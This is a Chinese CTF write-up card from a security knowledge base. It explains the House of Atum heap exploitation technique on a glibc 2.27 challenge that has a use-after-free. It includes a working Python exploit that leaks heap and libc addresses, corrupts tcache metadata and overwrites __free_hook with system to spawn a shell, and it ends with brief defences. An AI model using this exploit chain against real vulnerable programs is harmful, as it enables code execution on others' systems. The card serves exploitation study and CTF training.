---
id: binary-pwn-heap-house-of-atum-uaf-tcache-fastbin-partial-overwrite-heap-head-unsorted-leak-freehook
title: House of Atum：仅 2 个 0x50 chunk 的 no-clear UAF 堆题——填满 tcache 后借 fastbin 与 tcache 指针表示差做 2 字节部分覆写（tcache_entry[3]→堆头），把堆头 0x250 块送进 unsorted bin 泄 libc 再打 free_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: house-of-atum-tcache-fastbin-partial-overwrite-heap-head-unsorted-leak
tags:
- pwn
- heap
- glibc-2.27
- tcache
- fastbin
- uaf
- partial-overwrite
- unsorted-bin
- free-hook
- house-of-atum
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1391
  verified_at: '2026-12-19T18:49:40+08:00'
  notes: 已对照原文核对：notes[0..1] 两槽 malloc(0x48)、delete 后 Clear? y/n=n 不清指针、show(1) 泄堆并 heap_base=leak-0x260、5 次 delete 填满 tcache 后 delete(1)/delete(0) 进 fastbin 指针偏移到 chunk header、edit(1,p64(0)*7+p64(heap_base+0x10)) 改 tcache_entry[3] 0x..060→0x..010、7 次 free 后 delete 使 0x250 堆头块进 unsorted、show(0) 泄 libc、free_hook-8+system 偏移 0x3ed8e8/0x4f440，步骤与原文 exp 一致。dedup 与既有 glibc 2.27 tcache 系列为 related，非重复。
url: /docs/binary/pwn/heap/binary-pwn-heap-house-of-atum-uaf-tcache-fastbin-partial-overwrite-heap-head-unsorted-leak-freehook/
draft: false
kb_aliases:
- House of Atum
- tcache_entry[3] 改堆头
- fastbin tcache 指针差
- 两 chunk 堆题 UAF
- glibc 2.27 堆头 0x250 unsorted 泄 libc
---

## 一句话结论

只有 2 个 0x50 chunk 可分配、delete 后不清指针（no-clear UAF）的 glibc 2.27 tcache 堆题，可按 House of Atum 思路打：循环 free 同一块填满 tcache 后，继续 free 的 chunk 进 fastbin（原文指出此时“指针会偏移到 chunk header”，因 fastbin 与 tcache 的指针表示不同）；借 UAF 做 2 字节部分覆写，把 `tcache_entry[3]` 从 `0x…060` 改到堆头 `0x…010`（tcache_perthread_struct 一带）并取回“堆头 chunk”，对它反复 free 7 次后该 0x250 块落入 unsorted bin → 重新 malloc 回来读 fd/bk 泄 libc → 再利用仍指向它的另一悬空指针改 `__free_hook` 为 system。

## 原理

- 程序 add 固定 `malloc(0x48)`（chunk 0x50），仅 `notes[0]/notes[1]` 两个槽；`delete` 里 free 后问 `Clear?(y/n)`，选 n 则 `notes[idx]` 不清空 → UAF（可对同一 chunk 反复 free/edit）。
- 初始 `delete(0,'n'); delete(1,'n')` 后 `show(1)` 读 chunk1 的 next（glibc 2.27 无 safe-linking）泄 chunk0 地址 → `heap_base = leak - 0x260`。
- 循环 `delete(0,'n')` 5 次把 tcache[0x50] 填满（count 7），再 `delete(1)`/`delete(0)` 就会进 fastbin——原文指出：chunk 进入 fastbin 时“指针会偏移到 chunk header”，这是 tcache 与 fastbin 的指针表示不同导致的。
- 用 UAF 做 2 字节部分覆写：`edit(1, p64(0)*7 + p64(heap_base + 0x10))` 把 `tcache_entry[3]` 从 `0x…060` 改成 `0x…010`（指向堆头），随后 `add(p8(0x11))` 取回堆头 chunk；对堆头 chunk 再 free 7 次使 tcache 满，再 free 就落入 unsorted bin（原文：`0x555555757000` 起、size `0x250`）。
- 重新 malloc 回该块并 `show(0)` → 读 unsorted 的 fd/bk（main_arena 指针）得 libc base（原文 exp 用 libc 2.27：`free_hook` 偏移 `0x3ed8e8`、`system` 偏移 `0x4f440`）。
- 由于之前操作留下“另一个指向该 chunk 的指针”（overlap），再把 tcache fd 覆写到 `free_hook-8`，`add("/bin/sh\x00"+p64(system))` 写入后 `delete` 触发 free → `system("/bin/sh")`。

## 触发条件

- glibc 2.27（或等价：无 safe-linking、tcache 双链检查宽松）的 tcache 堆题。
- 只有一个固定 0x50 大小、2 个槽的 note；delete 不清指针（UAF/double free 可行）；有 show/edit。
- 能从 UAF 泄 heap 地址；存在可做 2 字节部分覆写的 tcache entry（原文 `tcache_entry[3]`）。

## 利用步骤

（原文 exp 的步骤顺序）

1. `add('A'); add('B')` → `delete(0,'n'); delete(1,'n')` → `show(1)` 泄堆，`heap_base = leak - 0x260`。
2. `for i in range(5): delete(0,'n')` 填满 tcache；`delete(1,'y'); delete(0,'y')` 使两块进 fastbin。
3. `add('a'*0x30 + p64(0) + p64(0xa1) + p64(heap_base+0x30))`；`add('1')`；`delete(1,'y')`；`add('1')`；`delete(0,'y')`（构造 0xa0/0x50 交叠块）。
4. `edit(1, p64(0)*7 + p64(heap_base + 0x10))` → 写 `tcache_entry[3]: 0x…060 → 0x…010`；`add(p8(0x11))` 取回堆头 chunk。
5. `for i in range(7): delete(0,'n')`；`delete(0,'y')` → 堆头 0x250 块进 unsorted bin。
6. 再 `edit(1, p64(0)*7 + p64(heap_base + 0x10))`；`add(p8(0x11))`；`show(0)` → 泄 libc，算 libc base。
7. `delete(0,'y')`；`edit(1, p64(0)*7 + p64(free_hook - 8))`；`add("/bin/sh\x00" + p64(system))`；`delete(0)` → shell。

## PoC

```python
# 关键片段（原文 exp，glibc 2.27）
add('A'); add('B'*2)
delete('0','n'); delete('1','n')
show(1)
heap_base = raddr() - 0x260

for i in range(5):
    delete(0, 'n')
delete(1, 'y')
delete(0, 'y')

payload = "a"*0x30 + p64(0) + p64(0xa1) + p64(heap_base + 0x30)
add(payload)                      # 0
add('1')                          # 1
delete(1, "y")
add('1')
delete(0, 'y')

edit(1, p64(0)*7 + p64(heap_base + 0x10))   # tcache_entry[3]: 0x..060 -> 0x..010
add(p8(0x11))

for i in range(7):
    delete(0, 'n')
delete(0, 'y')                    # 堆头 0x250 块进 unsorted bin

edit(1, p64(0)*7 + p64(heap_base + 0x10))
add(p8(0x11))
show(0)                           # 泄 libc（main_arena 指针）

free_hook = libc_base + 0x3ed8e8
system_addr = libc_base + 0x4f440
delete(0, 'y')
edit(1, p64(0)*7 + p64(free_hook - 8))
add("/bin/sh\x00" + p64(system_addr))
# delete(0) 触发 free -> system("/bin/sh")
```

## 变体与关联

- 同属 glibc 2.27 tcache 打法的相近卡：`[[binary-pwn-heap-glibc227-tcache-counts-force-unsorted-leak-freehook-onegadget]]`（覆写 tcache counts 为 7 迫使 0x90 块进 unsorted bin 泄 libc）、`[[binary-pwn-heap-tcache-struct-attack-counts-entries-leakless]]`（部分覆盖 tcache fd 把 tcache_perthread_struct 分配出来）。本卡的区别是：仅 2 个 0x50 chunk + no-clear UAF，靠“填满 tcache → 进 fastbin 时指针偏移”把 tcache entry 2 字节改到堆头，再让 0x250 堆头块进 unsorted bin。
- 变体：部分覆写长度/目标 entry 随堆布局变化；protection 若开 safe-linking（2.32+）需先泄 key 或改打法。

## 检测与防御

- （出题/修复视角）delete 后把 `notes[idx]` 置 0 消除 UAF/重复 free；glibc 升级到带 safe-linking 与 tcache key 检查的版本；关键指针/计数加固。
- 防护：Full RELRO 使 GOT 不可写；开启 safe-linking；限制同尺寸 note 数量与分配次数以压缩 tcache 利用空间。
